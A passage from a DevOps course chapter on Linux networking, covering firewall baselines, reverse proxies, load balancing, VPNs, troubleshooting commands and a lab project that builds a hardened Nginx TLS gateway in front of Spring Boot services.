    ROUTE -- "For this host" --> INPUT["input hook (policy drop!)"]
    INPUT --> APP["Socket: Nginx :443 / SSH :22"]
    ROUTE -- "Pass-through (VPN/Docker)" --> FWD["forward hook"]
    APP --> OUTPUT["output hook"]
    OUTPUT --> POSTROUTE["postrouting (SNAT/Masquerade)"]
    FWD --> POSTROUTE
    POSTROUTE --> NICOUT["NIC Egress"]
```

**Production Principle — Defense in Depth:**
1. **Default-deny inbound (`policy drop`)**; accept loopback (`iif lo`) and **`ct state established,related`** first!
2. **Never expose Spring Boot (`8081/8082`), PostgreSQL (`5432`), Redis (`6379`), or `/actuator` directly** to the public interface—bind apps to `127.0.0.1` (same host) *and* drop direct ports in `nftables`/Cloud Security Groups.
3. **Open both TCP/443 and UDP/443** if enabling HTTP/3 (QUIC).
4. **Prevent SSH Lockout:** Always allow SSH (`tcp dport 22`) *before* activating `policy drop`, and use `nft -c -f /etc/nftables.conf` syntax-check first!

```bash
# Ubuntu UFW quick baseline (good for single-host startups)
sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow OpenSSH
sudo ufw allow 80/tcp
sudo ufw allow 443/tcp
sudo ufw status verbose

# Direct nftables atomic inspection & syntax validation (preferred for IaC/enterprises!)
sudo nft list ruleset
sudo nft -c -f /etc/nftables.conf
```

---

## 2.10 Reverse Proxies and Load Balancing (Topics 15–16)

### A. Forward Proxy vs. Reverse Proxy

- **Forward Proxy** sits in front of **clients** (outbound control, corporate filtering, egress allow-listing).
- **Reverse Proxy** sits in front of **servers** (TLS termination, routing, buffering, rate limiting, header sanitization, hiding backend topology, zero-downtime blue/green swaps).

### B. Load Balancing Algorithms & Health Checks

| Algorithm | How It Works | Best For | Pitfall |
| :--- | :--- | :--- | :--- |
| **Round Robin** | Cycles sequentially (supports `weight=`) | Homogeneous stateless REST APIs | Can overload a slow node hit by heavy queries |
| **Least Connections** (`least_conn`) | Sends to backend with fewest active requests | Variable latency APIs, **LLM/RAG inference**, mixed queries | Slight state bookkeeping |
| **IP Hash** (`ip_hash`) | Hashes client IP to sticky backend | Legacy stateful sessions | Uneven skew behind corporate NAT / mobile carriers |
| **Consistent Hash** (`hash $key consistent`) | Minimal remapping when nodes join/leave | Caching layers, prompt-prefix/KV-cache locality in LLMs! | Requires good key cardinality |

- **Passive health checks** (Nginx OSS): `max_fails=3 fail_timeout=30s` marks a backend down after 3 errors. *(Active probing requires Nginx Plus, HAProxy, Envoy, or Kubernetes readiness probes in Phase 12.)*
- **L4 vs. L7 Load Balancing:**
  - **L4 (TCP/UDP — NLB, HAProxy TCP, IPVS):** forwards raw packets without terminating TLS; ultra-low latency, massive throughput.
  - **L7 (HTTP/gRPC — Nginx, ALB, Envoy, Traefik):** inspects URLs, headers, cookies, terminates TLS, routes `/api/v1/orders` vs `/api/v1/ai/chat`, applies rate limits.

> **AI / LLM Streaming Gotcha (SSE & Token Streaming):**  
> Default Nginx **`proxy_buffering on;`** buffers upstream responses until a chunk fills—**freezing ChatGPT-style token streaming** so users see nothing for 10 seconds and then everything at once! On Server-Sent Events (`text/event-stream`) or streaming LLM routes, explicitly configure:
> `proxy_buffering off; proxy_cache off; proxy_read_timeout 300s; proxy_set_header Connection "";`

---

## 2.11 VPNs: WireGuard, OpenVPN, and IPsec (Topic 17)

A **VPN** encapsulates encrypted packets inside an outer IP/UDP tunnel so private admin surfaces (SSH, `/actuator`, PostgreSQL, Kubernetes API) stay completely off the public Internet.

| Dimension | **WireGuard** | **OpenVPN** | **IPsec (IKEv2)** |
| :--- | :--- | :--- | :--- |
| **Implementation** | **In-kernel Linux** (~4k lines of code!) | User-space daemon (TLS/OpenSSL) | Kernel + daemon (`strongSwan`) |
| **Crypto** | Modern fixed suite (Noise, Curve25519, ChaCha20-Poly1305) | Configurable TLS 1.3 / X.509 | Configurable (IKEv2/AES-GCM) |
| **Throughput & Latency** | **Fastest** (zero-copy kernel path, fast roaming!) | Moderate | High (hardware offload) |
| **Port / Firewall** | **UDP** (`51820`) — easily blocked by strict corporate Wi-Fi | UDP or **TCP/443** fallback | UDP 500/4500 (NAT traversal) |
| **Enterprise Fit** | DevOps admin VPNs, mesh overlays (Tailscale/Netbird) | Legacy corporate TCP/443 fallback | Site-to-site router/AWS VPC tunnels |

---

## 2.12 Network Troubleshooting & Essential CLI Toolkit (Topics 18–20)

### B. Layered Network Triage Flowchart

```mermaid
flowchart TD
    ERR["Network Failure: App Unreachable / Slow / 502 / 504"] --> DNS["L7 DNS: dig +short host & resolvectl"]
    DNS -- "NXDOMAIN / Wrong IP" --> FIXDNS["Fix DNS record, TTL, search domain, or /etc/hosts"]
    DNS -- "IP Correct" --> REACH["L3 Route/ICMP: ip route get IP & ping / mtr -rn"]
    REACH -- "100% loss" --> FIXL3["Note: ICMP may be blocked! Check TCP next; check SG/NACL/route table"]
    REACH -- "OK or ICMP blocked" --> PORT["L4 Socket: ss -tlnp (server) & curl -v / nc -vz IP PORT (client)"]
    PORT -- "Connection refused" --> FIXPROC["Nothing listening on that IP:port (bound to 127.0.0.1 vs 0.0.0.0?)"]
    PORT -- "Timeout" --> FIXFW["Firewall/SG/NACL silent drop or asymmetric routing! Check nft list ruleset"]
    PORT -- "Connected" --> TLS["L6 TLS: openssl s_client -servername HOST (chain, SAN, expiry)"]
    TLS -- "Cert/Chain error" --> FIXTLS["Install fullchain.pem, fix SAN/clock skew (chrony)"]
    TLS -- "TLS OK" --> HTTP["L7 HTTP: curl -svo /dev/null -w timing breakdown"]
    HTTP -- "Still mystery" --> PCAP["Capture wire truth: sudo tcpdump -ni any port 443 -w cap.pcap -> Wireshark"]
```

### C. High-Signal CLI Commands (Topics 19–20)

#### 1. `curl` Timing Breakdown (pinpoints DNS vs. TCP vs. TLS vs. slow backend TTFB!)
```bash
curl -sS -o /dev/null -w \
  "code=%{http_code} dns=%{time_namelookup}s tcp=%{time_connect}s tls=%{time_appconnect}s ttfb=%{time_starttransfer}s total=%{time_total}s\n" \
  https://api.nexusflow.example/healthz

# Test a new Nginx vhost BEFORE DNS points to it (preserves SNI + Host header!):
curl -vk --resolve api.nexusflow.example:443:127.0.0.1 https://api.nexusflow.example/api/v1/orders
```

#### 2. `dig` DNS Investigation
```bash
dig +short api.nexusflow.example A
dig +trace api.nexusflow.example A              # Full root -> TLD -> auth delegation chain
dig @1.1.1.1 api.nexusflow.example +noall +answer +ttlid
```

#### 3. `ping`, `traceroute`, and `mtr`
```bash
ping -c 4 1.1.1.1
traceroute -n -T -p 443 api.nexusflow.example   # TCP traceroute works when ICMP is filtered!
mtr -rn -c 20 203.0.113.20                      # Combined ping + traceroute packet-loss stats
```

#### 4. `tcpdump` & Wireshark Analysis (Topic 20)
```bash
# Capture SYN/RST/FIN flags live on port 8081 (no DNS resolution -n, no truncation -s0)
sudo tcpdump -ni lo 'tcp port 8081 and (tcp[tcpflags] & (tcp-syn|tcp-rst|tcp-fin) != 0)'

# Capture HTTP/TLS traffic to a .pcap file for Wireshark GUI inspection
sudo tcpdump -ni eth0 host 203.0.113.10 and port 443 -s0 -c 500 -w /tmp/edge_443.pcap

# Quick Wireshark display filters (GUI or tshark CLI):
#   tcp.analysis.retransmission        -> Packet loss / congestion
#   tcp.flags.reset == 1               -> Service crash / refused / firewall RST
#   tls.handshake.type == 1            -> ClientHello (inspect SNI & ciphers)
#   http.response.code >= 500          -> Backend 5xx failures (unencrypted legs)
```

> **Security Warning:** Packet captures (`.pcap`) on unencrypted internal legs (`127.0.0.1:8081`) capture **full request headers, cookies, JWTs, and PII** in plaintext! Restrict captures with `umask 0077`, limit packet count (`-c`), and delete `.pcap` files immediately after triage.

---

<!-- SOURCE: chapters/phase_02_networking/04_industry_tradeoffs_best_practices.md -->

# Phase 02 (Part 4) — Industry Application, Trade-Offs, and Production Best Practices

## 2.13 Industry-Level Application (Section D)

| Organization / Workload | Networking Architecture | Primary Edge Pattern |
| :--- | :--- | :--- |
| **Startups** | Single VPC/VM, UFW/Security Groups, Let's Encrypt auto-TLS | Nginx / Caddy reverse proxy on 1–2 hosts fronting monolith/Spring Boot |
| **B2B SaaS** | Multi-AZ VPC, private subnets for app/DB, NAT GW, CDN | AWS ALB / Cloudflare edge → Ingress/Nginx → microservices |
| **FinTech / Regulated** | Strict egress allow-lists, private VPC links, **mTLS**, WAF, IPsec site-to-site | Dedicated HAProxy/Envoy/Nginx + zero-trust internal identity + full packet/flow logs |
| **Product Engineering** | Dual-stack IPv4/IPv6 edge, HTTP/2 & HTTP/3 QUIC, regional CDNs | Managed L7 CDN + regional L7 LB + gRPC internal east-west |
| **Cloud-Native / K8s** | Overlay/VPC CNI (1 IP per pod!), NetworkPolicies, Gateway API | Envoy/Nginx Gateway API controller (graduating from Ingress in Phase 12!) |
| **AI / LLM & RAG** | Long-lived **SSE streaming** (`proxy_buffering off`), large uploads (PDFs/images), high egress throughput | Dedicated AI API gateway (rate limit by **tokens/min**, not just req/s — Phase 18!) + prefix-aware routing for KV-cache reuse |

---

## 2.14 Comprehensive Trade-Off Analyses (Section E)

### E.1 Reverse Proxy / Edge Selection: Nginx vs. HAProxy vs. Envoy vs. Caddy

| Criterion | **NGINX 1.30 (OSS)** | **HAProxy** | **Envoy Proxy** | **Caddy** |
| :--- | :--- | :--- | :--- | :--- |
| **Static files & general HTTP** | **Best-in-class** | Not designed for static files | Moderate | Very good |
| **Active health checks / L4 LB** | Passive only (active is Plus!) | **Best-in-class** | **Best-in-class** | Basic |
| **Dynamic xDS / K8s / gRPC** | Reload-based | Runtime API + reload | **Native xDS / zero-reload** | Admin JSON API |
| **Auto TLS (ACME)** | Needs `certbot` | External/lua | External (cert-manager) | **Built-in automatic!** |
| **Ops complexity** | **Low** (ubiquitous!) | Medium | High (built for control planes!) | **Very low** |

**Decision Rule:** Choose **Nginx 1.30** for rock-solid VMs, static assets, and multi-Spring-Boot reverse proxying (Phase 02). Choose **HAProxy** for ultra-high-throughput L4/L7 TCP+active-check clusters. Choose **Envoy** behind Kubernetes Gateway API / Istio / modern AI gateways (Phases 12 & 18). Choose **Caddy** for rapid small-team deployments wanting zero-config HTTPS.

### E.2 Edge TLS Termination vs. End-to-End TLS / mTLS

- **TLS Termination at Proxy (HTTP to `127.0.0.1`):** Lowest CPU/cert overhead, enables L7 caching/inspection/WAF. Safe **only** on localhost or strictly isolated private networks.
- **End-to-End TLS (Re-encryption) / mTLS:** Mandatory for FinTech, PCI-DSS, HIPAA, and zero-trust multi-host clusters where east-west sniffing is a threat. Higher certificate lifecycle complexity (solved by cert-manager/service mesh in Phases 12 & 15).

### E.3 Firewalling: `nftables` vs. `ufw` vs. Cloud Security Groups

- **`ufw`:** fastest human syntax for single Ubuntu nodes; limited expressive power for complex NAT/Docker/Kubernetes interactions.
- **`nftables`:** atomic ruleset reloads (`nft -f`), native sets/maps, IPv4+IPv6 unified `inet` tables, zero legacy bloat—best for IaC and Ansible fleets (Phase 05).
- **Cloud Security Groups (Phase 11):** stateful virtual firewalls outside the VM OS (even a misconfigured host won't drop packets prematurely or accidentally leak ports). **Best practice:** pair Cloud SGs (outer perimeter) **with** host `nftables` / `127.0.0.1` bindings (inner defense-in-depth)!

### E.4 HTTP/2 vs. HTTP/3 (QUIC)

- Enable **HTTP/2** (`http2 on;`) unconditionally over TLS 1.3—universal client support, dramatic multiplexing gains.
- Add **HTTP/3 (QUIC)** for mobile/high-loss public web users—**but verify UDP/443 firewall rules, cloud LB support, and fallback TCP/443** (some corporate networks still block UDP/443!).

---

## 2.15 Production Best Practices Checklist (Section G)

### Security
- [ ] **TLS 1.3 + TLS 1.2 only** (modern AEAD ciphers); disable TLS 1.0/1.1, `server_tokens off;`, weak DH params.
- [ ] **Anti-spoofing:** Overwrite `X-Forwarded-Proto`, `X-Forwarded-Host`, `X-Forwarded-Port`, and `X-Real-IP` at the public edge—never blindly trust client-supplied values!
- [ ] **Spring Boot 4.2+:** Set `server.request.header.forwarded.strategy: web-server` (or `framework` if rewriting path prefixes via `X-Forwarded-Prefix`), **and restrict exposure** to trusted proxy peers only.
- [ ] **Block internal endpoints publicly:** Explicitly `deny all;` on `/actuator` (except maybe `/actuator/health/readiness` if needed behind ACL) and `/metrics` at the Nginx edge.
- [ ] **Bind internal backends to `127.0.0.1`** (or private VLAN) and verify via `ss -tlnp` + `nftables`.
- [ ] **Automate certificate renewal** (`certbot renew --dry-run` via `systemd` timer) + alert **< 21 days before expiry**.
- [ ] Set HSTS (`Strict-Transport-Security`), `X-Content-Type-Options: nosniff`, `Referrer-Policy`, and `client_max_body_size` deliberately per route.

### Performance, Reliability & Cost
- [ ] Always enable **`proxy_http_version 1.1;`** + **`proxy_set_header Connection "";`** + **`keepalive 32;`** inside `upstream` blocks to eliminate `TIME_WAIT` port exhaustion!
- [ ] Explicitly tune `proxy_connect_timeout` (fast, e.g., `3s–5s`), `proxy_send_timeout`, and `proxy_read_timeout` (short for REST `15s–30s`, long `300s` + `proxy_buffering off;` for SSE/AI streaming!).
- [ ] **Do NOT retry non-idempotent `POST` requests** blindly (`proxy_next_upstream` safe only for `GET`/`HEAD`/idempotent endpoints).
- [ ] Emit **JSON access logs** including `$request_time` (total client time) AND `$upstream_response_time` (backend time) — instantly separates slow network clients from slow Spring Boot/DB/LLM code!
- [ ] **Test before reload:** Always run **`sudo nginx -t && sudo systemctl reload nginx`** (graceful zero-downtime worker reload—never `restart` in production!).
- [ ] Enable `gzip` / Brotli for JSON/JS/CSS (never compress already-compressed images/PDFs or sensitive reflected payloads—BREACH risk on CSRF tokens!).
- [ ] Track NAT Gateway data-processing fees and cross-AZ traffic costs in cloud deployments (Phase 11 FinOps — e.g., use VPC Endpoints for S3/ECR!).

---

<!-- SOURCE: chapters/phase_02_networking/05_project_02_nginx_reverse_proxy.md -->

# Phase 02 (Part 5) — Industry Project 02: NexusFlow Edge Gateway (Nginx 1.30 + Spring Boot 4.2)

> **Project Directory:** `projects/phase-02-nginx-reverse-proxy/`  
> **Builds On:** Phase 01 hardened Ubuntu 26.04 / 24.04 node (`systemd` sandboxing, `nexusops`, `syshealth.sh`, OpenSSH hardening)  
> **Verified Baseline:** **NGINX 1.30.x** (`http2 on;`), **OpenSSL 3.5 LTS** (TLS 1.3), **Java 25 LTS / Spring Boot 4.2.1**, **`nftables`**, **WireGuard**

---

## 1. Business Scenario

**NexusFlow** now runs two distinct Spring Boot microservices—**`order-service`** (2 replicas for redundancy on `127.0.0.1:8081` & `8082`) and **`catalog-service`** (`127.0.0.1:8083`)—plus an upcoming FastAPI/vLLM streaming AI endpoint (`127.0.0.1:8000`). Exposing raw JVM ports over plaintext HTTP is unacceptable for production customers, browsers, and compliance audits.

## 2. Business Problem

1. Clients cannot reach multiple services cleanly over a single canonical HTTPS domain (`api.nexusflow.example:443`).
2. Plain HTTP exposes tokens, payloads, and credentials on the wire.
3. Without a reverse proxy, Spring Boot `/actuator` endpoints risk public exposure, non-idempotent requests suffer poor failover, and spoofed `X-Forwarded-For` headers bypass IP rate limits and audit logs.
4. Opening new TCP connections per request risks `TIME_WAIT` port exhaustion under burst traffic.
5. Future LLM token streaming breaks if default proxy response buffering stays enabled.

## 3. Project Objectives

Deploy a production-grade **NGINX 1.30** L7 edge gateway that:
- Terminates **TLS 1.3 / TLS 1.2** with modern **HTTP/2** (`http2 on;`) and optional **HTTP/3 QUIC** readiness.
- Routes `/api/v1/orders`, `/api/v1/catalog`, `/api/v1/ai/stream`, and `/healthz` cleanly while returning `403` on `/actuator` and `/metrics`, `404` on unknown routes, and `444` on unknown `Host` headers.
- Sanitizes `X-Forwarded-*` and RFC 7239 `Forwarded` headers at the edge and integrates with **Spring Boot 4.2 `server.request.header.forwarded.strategy: web-server`**.
- Reuses upstream TCP sockets via `keepalive` + `least_conn` load balancing.
- Protects backend ports via **`127.0.0.1` loopback binding** + **`nftables` default-drop firewall** + **WireGuard admin VPN template**.

## 4. Functional Requirements

| ID | Requirement | Component |
| :--- | :--- | :--- |
| FR-01 | Canonical HTTP→HTTPS `301` redirect preserving `/.well-known/acme-challenge/` | `nginx/conf.d/nexusflow.conf` |
| FR-02 | Modern TLS 1.3/1.2 + `http2 on;` + HSTS/security headers | `nginx/snippets/tls-params.conf`, `security-headers.conf` |
| FR-03 | `least_conn` + `keepalive` upstreams across `order-service` ×2 & `catalog-service` | `nginx/conf.d/nexusflow.conf` |
| FR-04 | Anti-spoofing `X-Forwarded-*` & `X-Request-ID` propagation | `nginx/snippets/proxy-common.conf` |
| FR-05 | Unbuffered SSE/LLM streaming route (`proxy_buffering off; proxy_read_timeout 300s;`) | `nginx/conf.d/nexusflow.conf` |
| FR-06 | Structured JSON access log (`$request_time` vs `$upstream_response_time`) | `nginx/nginx.conf` |
| FR-07 | Spring Boot 4.2 microservices honoring `X-Forwarded-Proto` safely | `spring-boot/order-service`, `catalog-service` |
| FR-08 | Offline config/security validator + zero-dependency mock cluster + unit tests | `scripts/`, `tests/` |

## 5. Non-Functional Requirements

- **Security:** `server_tokens off;`, TLS 1.0/1.1 disabled, `/actuator` & `/metrics` denied externally, `nftables` `policy drop`, `systemd` sandboxing override on `nginx.service`, `0600` private keys.
- **Performance:** `worker_processes auto;`, `worker_connections 4096;`, `keepalive 32;`, gzip for JSON/text, `epoll` event loop.
- **Availability:** Zero-downtime reloads (`nginx -t && systemctl reload nginx`), passive upstream failover (`max_fails=3 fail_timeout=15s`).
- **Observability:** Correlation ID (`$nexus_req_id`) echoed to clients, forwarded to Spring Boot, and written into JSON access logs.

## 6. Technology Selection

- **NGINX 1.30.x stable** (over HAProxy/Envoy here for simplicity, static/HTTP excellence, and ubiquitous ops familiarity; Envoy introduced in Phases 12/18).
- **OpenSSL 3.5 LTS** (modern TLS 1.3 AEAD ciphers, ECDSA P-256 lab certs).
- **Java 25 LTS / Spring Boot 4.2.1** (recurring **NexusFlow** stack using unified `server.request.header.forwarded`).
- **`nftables`** (default Linux firewall on Ubuntu 26.04) + **WireGuard** (admin-only VPN template).

## 7. Architecture Diagram

```mermaid
flowchart LR
    C["Browser / curl / Mobile Client"] -- "HTTPS :443 (TLS 1.3 + HTTP/2)" --> NFT["nftables Edge Firewall (policy drop; allow 80/443/22/51820)"]
    ADM["SRE Laptop (WireGuard wg0 :51820)"] -- "Encrypted Tunnel 10.99.0.0/24" --> NFT
    NFT --> NGX["NGINX 1.30 Reverse Proxy (systemd sandboxed, json_edge logs)"]

    NGX -- "/healthz (200 JSON)" --> NGX
    NGX -- "/actuator or /metrics" --> DENY["403 Forbidden"]
    NGX -- "/api/v1/orders (least_conn + keepalive 32)" --> ORD1["order-01 (127.0.0.1:8081)"]
    NGX -- "/api/v1/orders" --> ORD2["order-02 (127.0.0.1:8082)"]
    NGX -- "/api/v1/catalog (keepalive 16)" --> CAT1["catalog-01 (127.0.0.1:8083)"]
    NGX -. "/api/v1/ai/stream (proxy_buffering off)" .-> AI["FastAPI / vLLM Stub (127.0.0.1:8000, Phase 17-18)"]
```

#### Request Correlation & Header-Sanitization Flow

```mermaid
sequenceDiagram
    participant Client as Client (Spoof attempt: X-Forwarded-For: 1.2.3.4)
    participant Edge as NGINX 1.30
    participant SB as Spring Boot 4.2 (order-01 :8081)

    Client->>Edge: GET /api/v1/orders (TLS 1.3, spoofed XFF)
    Edge->>Edge: Overwrite X-Forwarded-For=$remote_addr, X-Forwarded-Proto=https, clear Forwarded=""
    Edge->>Edge: Generate/pass X-Request-ID ($nexus_req_id)
    Edge->>SB: HTTP/1.1 keep-alive GET /api/v1/orders
    SB->>SB: web-server strategy parses trusted X-Forwarded-Proto -> isSecure()=true
    SB-->>Edge: 200 OK JSON (instance=order-01, scheme=https, req_id)
    Edge-->>Client: 200 OK + HSTS + nosniff + X-Request-ID
```
## 8. Architecture Explanation

- **Public port discipline:** Only ports `80` (redirect + ACME), `443` (HTTPS), `22` (SSH — later moved strictly behind `wg0` or SSM), and `51820/udp` (WireGuard) are open. Direct TCP probes to `8000` and `8081–8083` are both unreachable (loopback bind) *and* dropped at `nftables`.
- **`add_header` gotcha prevented:** Notice `nexusflow.conf` keeps all shared headers in `security-headers.conf` at the `server` block (locations never introduce ad-hoc `add_header` calls without re-including the snippet!).
- **Spring Boot 4.2 compatibility:** Using `server.request.header.forwarded.strategy: web-server` (Tomcat `RemoteIpValve`) avoids setting the deprecated `server.forward-headers-strategy` alongside it (which fails startup!).

## 9. Infrastructure Requirements

- **Local offline validation:** Python 3.12+ and GNU Bash 5.2+ (no root, no Maven required if using `scripts/mock_backends.py`).
- **Lab VM (`nexus-app-01`):** Ubuntu 26.04 LTS (or 24.04), 2 vCPU, 4 GB RAM, 25 GB disk, Nginx 1.30 (or distro package — check `nginx -v`!), OpenSSL 3.5+, JDK 25 & Maven 3.9+ for full Spring Boot execution.

## 10. Complete Folder Structure

```text
projects/phase-02-nginx-reverse-proxy/
├── README.md
├── Makefile
├── nginx/
│   ├── nginx.conf
│   ├── conf.d/
│   │   └── nexusflow.conf
│   └── snippets/
│       ├── tls-params.conf
│       ├── security-headers.conf
│       └── proxy-common.conf
├── firewall/
│   └── nftables-edge.conf
├── vpn/
│   └── wg0.conf.example
├── systemd/
│   └── nginx-override.conf
├── spring-boot/
│   ├── order-service/     (pom.xml, application.yml, OrderServiceApplication.java)
│   └── catalog-service/   (pom.xml, application.yml, CatalogServiceApplication.java)
├── scripts/
│   ├── generate_dev_certs.sh
│   ├── net_diag.sh
│   ├── test_nginx_config.py
│   └── mock_backends.py
└── tests/
    └── test_proxy_config.py
```

## 11. Installation Instructions (Ubuntu 26.04 / 24.04 Lab VM)

```bash
# 1. Install Nginx, OpenSSL, nftables (check nginx -v >= 1.25.1 for `http2 on;`)
sudo apt-get update && sudo apt-get install -y nginx openssl nftables wireguard-tools jq curl dnsutils mtr-tiny tcpdump

# 2. Copy configs & snippets (back up original /etc/nginx/nginx.conf first!)
sudo cp /etc/nginx/nginx.conf /etc/nginx/nginx.conf.orig
sudo cp nginx/nginx.conf /etc/nginx/nginx.conf
sudo cp nginx/snippets/*.conf /etc/nginx/snippets/
sudo cp nginx/conf.d/nexusflow.conf /etc/nginx/conf.d/
sudo rm -f /etc/nginx/sites-enabled/default

# 3. Generate lab ECDSA P-256 SAN cert (production uses certbot / Let's Encrypt!)
sudo bash scripts/generate_dev_certs.sh api.nexusflow.example /etc/nginx/ssl

# 4. Apply systemd override & validate BEFORE reload
sudo mkdir -p /etc/systemd/system/nginx.service.d
sudo cp systemd/nginx-override.conf /etc/systemd/system/nginx.service.d/override.conf
sudo systemctl daemon-reload
sudo nginx -t && sudo systemctl enable --now nginx && sudo systemctl reload nginx

# 5. Validate firewall syntax (DO NOT apply until SSH port is confirmed!)
sudo nft -c -f firewall/nftables-edge.conf
```

## 12. Complete Source Code & 13. Configuration Files

All complete, executable files live under `projects/phase-02-nginx-reverse-proxy/`:
- **Nginx:** `nginx/nginx.conf`, `nginx/conf.d/nexusflow.conf`, `nginx/snippets/{tls-params,security-headers,proxy-common}.conf`
- **Firewall & VPN & `systemd`:** `firewall/nftables-edge.conf`, `vpn/wg0.conf.example`, `systemd/nginx-override.conf`
- **Spring Boot 4.2.1 / Java 25:** `spring-boot/order-service/` & `spring-boot/catalog-service/` (`pom.xml`, `application.yml`, controllers returning `scheme_seen_by_spring`, `is_secure`, `instance`, `request_id`)
- **Automation & Testing:** `scripts/{generate_dev_certs.sh,net_diag.sh,test_nginx_config.py,mock_backends.py}`, `tests/test_proxy_config.py`

## 14. Step-by-Step Implementation & 15. Execution Commands

```bash
# Option A: Run zero-dependency Python mock backends locally (simulates 8081, 8082, 8083)
python3 projects/phase-02-nginx-reverse-proxy/scripts/mock_backends.py

# Option B: Build & launch actual Spring Boot 4.2 services (JDK 25 + Maven installed)
#   Terminal 1: SERVER_PORT=8081 INSTANCE_ID=order-01 mvn -f spring-boot/order-service/pom.xml spring-boot:run
#   Terminal 2: SERVER_PORT=8082 INSTANCE_ID=order-02 mvn -f spring-boot/order-service/pom.xml spring-boot:run
#   Terminal 3: SERVER_PORT=8083 INSTANCE_ID=catalog-01 mvn -f spring-boot/catalog-service/pom.xml spring-boot:run

# Verify TLS 1.3, HTTP/2, load balancing across order-01/order-02, anti-spoofing, and /actuator block:
curl -vk --http2 --resolve api.nexusflow.example:443:127.0.0.1 \
  -H "X-Forwarded-For: 1.2.3.4" -H "X-Forwarded-Proto: http" \
  https://api.nexusflow.example/api/v1/orders
curl -sk -o /dev/null -w "%{http_code}\n" --resolve api.nexusflow.example:443:127.0.0.1 \
  https://api.nexusflow.example/actuator/health    # Expect: 403!
curl -sk --resolve api.nexusflow.example:443:127.0.0.1 \
  https://api.nexusflow.example/healthz            # Expect: 200 JSON!
```

## 16. Testing and Validation

Verified offline execution against Python 3.12.10 & GNU Bash 5.3.20:

```text
OK: All Nginx 1.30, TLS, anti-spoofing, upstream, and Spring Boot 4.2 checks passed.
test_balanced_braces_checker ... ok
test_mock_backends_round_trip_and_forwarded_headers ... ok
test_nexusflow_vpc_cidr_non_overlapping ... ok
test_nftables_rules_present ... ok
test_static_nginx_and_spring_config ... ok
Ran 5 tests in 1.829s — OK
BASH_SYNTAX=0,0 (generate_dev_certs.sh, net_diag.sh)
```

*(Note: During development, our validator regex accidentally matched `TLSv1` inside `TLSv1.3` because `.` creates a `\b` word boundary; fixed via exact token matching against `{"SSLv2","SSLv3","TLSv1","TLSv1.0","TLSv1.1"}`. Live `nginx -t`, `nft -c`, `openssl req`, and `mvn spring-boot:run` run on your Ubuntu lab VM.)*

## 17. Failure Simulation Drills

1. **Single-Replica Failover:** Kill `order-01` (`8081`) and send 10 consecutive requests to `/api/v1/orders` → confirm `order-02` handles 100% after `proxy_next_upstream` retry (check `$upstream_addr` in `/var/log/nginx/access.log`!).
2. **All-Backends-Down (`502`):** Stop both `8081` & `8082` → confirm Nginx returns **`502 Bad Gateway`** while `/healthz` continues returning **`200`** (decoupled edge liveness!).
3. **Header-Spoofing Test:** Send `-H "X-Forwarded-Proto: http" -H "X-Forwarded-For: 198.51.100.99"` → confirm Spring Boot still reports `"scheme_seen_by_spring": "https"` and `"client_ip": "127.0.0.1"` (edge overwrote both!).
4. **Rate-Limit Trigger (`429`):** Fire 80 rapid requests (`seq 80 | xargs -P20 ...`) → confirm excess requests return `429 Too Many Requests`.

## 18. Troubleshooting

- **`502 Bad Gateway`:** Check `sudo tail -n 30 /var/log/nginx/error.log` for `Connection refused` (backend down or wrong port) or `Permission denied` (SELinux `httpd_can_network_connect` boolean on RHEL!).
- **`504 Gateway Timeout`:** Slow backend query or LLM inference exceeding `proxy_read_timeout`; inspect `$upstream_response_time` in JSON access logs.
- **Wrong redirect loop (`http://` → `https://` → `http://`):** Missing `X-Forwarded-Proto $scheme;` or missing Spring Boot `forwarded.strategy: web-server`.
- **`nginx: [warn] protocol options redefined` or deprecated `http2`:** Migrate to `http2 on;` directive (Nginx 1.25.1+/1.30).
- **Unknown host still hits site:** Verify `default_server` block returning `444` is loaded.

## 19. Security Implementation

- TLS 1.3/1.2 AEAD ciphers, `ssl_session_tickets off`, HSTS, `nosniff`, `DENY` framing, `server_tokens off`.
- Public `/actuator` and `/metrics` denied; unknown hosts dropped (`444`).
- Anti-spoofing overwrite on `X-Forwarded-*` + cleared RFC 7239 `Forwarded`.
- Loopback binding + `nftables` `policy drop` + rate-limited SSH + WireGuard admin VPN template.
- `systemd` drop-in (`NoNewPrivileges=true`, `PrivateTmp=true`, `ProtectHome=true`, `MemoryMax=768M`).

## 20. Performance Optimization

- Upstream `keepalive 32;` + `proxy_http_version 1.1;` + `Connection "";` eliminates per-request TCP handshakes and `TIME_WAIT` exhaustion.
- `least_conn` handles variable Spring Boot / AI query latencies better than naive round-robin.
- `gzip` reduces JSON payloads by ~65–80%; `worker_rlimit_nofile 65535` supports high concurrency.

## 21. Cost Analysis

- **Software license cost:** **$0** (NGINX 1.30 OSS, OpenSSL 3.5, `nftables`, WireGuard, Spring Boot).
- **Compute footprint:** Nginx handles several thousand RPS on **1 vCPU / < 100 MiB RAM**—runs comfortably co-located in labs or on minimal edge instances (`t3.small`/`t4g.small` equivalents in Phase 11) before scaling to managed ALB/NLB + EKS Ingress.

## 22. Production Deployment Strategy

1. Validate configs via `scripts/test_nginx_config.py` and `nginx -t` in CI (Phases 07–08).
2. Manage templates + TLS cert rotation via Ansible (Phase 05) or containers/K8s Ingress/Gateway API (Phases 09 & 12).
3. Replace self-signed lab certs with Let's Encrypt ACME / AWS ACM (Phase 11).
4. Ship JSON access logs (`json_edge`) to Loki/ELK and scrape metrics into Prometheus/Grafana (Phase 14).

## 23. Final Deliverables

- Complete Nginx 1.30 config suite, `nftables` edge ruleset, WireGuard admin template, `systemd` drop-in, two Spring Boot 4.2.1 / Java 25 services, SAN cert generator, `net_diag.sh`, static security linter, mock backend simulator, and passing automated unittest suite under `projects/phase-02-nginx-reverse-proxy/`.

## 24. Interview Discussion

Highlight: (1) modern Nginx 1.30 `http2 on;` + HTTP/3 readiness, (2) preventing `TIME_WAIT` exhaustion via upstream `keepalive`, (3) defense against `X-Forwarded-*` spoofing paired with Spring Boot 4.2 `server.request.header.forwarded.strategy`, (4) why `proxy_buffering off;` matters for LLM SSE streaming, and (5) `nftables` + `127.0.0.1` defense-in-depth plus WireGuard for private admin endpoints.

---

<!-- SOURCE: chapters/phase_02_networking/06_exercises_and_interviews.md -->

# Phase 02 (Part 6) — Practical Exercises and Interview Preparation

## 2.16 Hands-On Practical Exercises (Section H)

### Beginner Exercises
1. **CIDR Subnetting Drill:** Divide `10.50.0.0/20` into four equal subnets, list network address, broadcast address, first/last usable IP, and AWS usable IP count (subtract 5 reserved!). Verify using Python's `ipaddress` module.
